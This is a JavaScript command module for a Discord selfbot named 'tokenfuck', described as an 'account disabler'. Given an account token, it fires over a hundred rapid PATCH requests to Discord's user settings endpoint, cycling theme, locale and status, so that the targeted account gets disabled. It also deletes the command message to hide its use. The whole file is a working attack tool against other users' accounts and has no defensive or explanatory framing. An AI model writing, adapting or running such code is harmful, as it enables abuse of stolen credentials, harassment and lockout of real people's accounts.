const https = require('https');

module.exports = {
    name: 'tokenfuck',
    description: 'Spam-patch a token to disable it (account disabler).',
    aliases: ['tokenfucker', 'disabletoken', 'crash'],
    cooldown: 5,
    async execute(client, message, args) {
        await message.delete().catch(() => {});
        const token = args[0];
        if (!token) return message.channel.send('Usage: `tokenfuck <token>`').then(m => setTimeout(() => m.delete().catch(() => {}), 4000));

        const payload = JSON.stringify({
            theme: 'light', locale: 'ja',
            message_display_compact: false,
            inline_embed_media: false,
            status: 'invisible'
        });

        const statuses = ['online', 'idle', 'dnd', 'invisible'];
        const locales = ['ja', 'ko', 'zh-CN', 'zh-TW', 'ru', 'uk', 'el'];
        let count = 0;

        const interval = setInterval(async () => {
            const setting = JSON.stringify({
                theme: count % 2 === 0 ? 'light' : 'dark',
                locale: locales[count % locales.length],
                status: statuses[count % statuses.length]
            });
            const req = https.request({
                hostname: 'discord.com',
                path: '/api/v9/users/@me/settings',
                method: 'PATCH',
                headers: { 'Authorization': token, 'Content-Type': 'application/json', 'Content-Length': setting.length }
            });
            req.write(setting);
            req.end();
            count++;
            if (count > 100) clearInterval(interval);
        }, 100);

        await message.channel.send(`💀 Tokenfuck started on \`${token.slice(0, 20)}...\``).then(m => setTimeout(() => m.delete().catch(() => {}), 5000));
    }
};
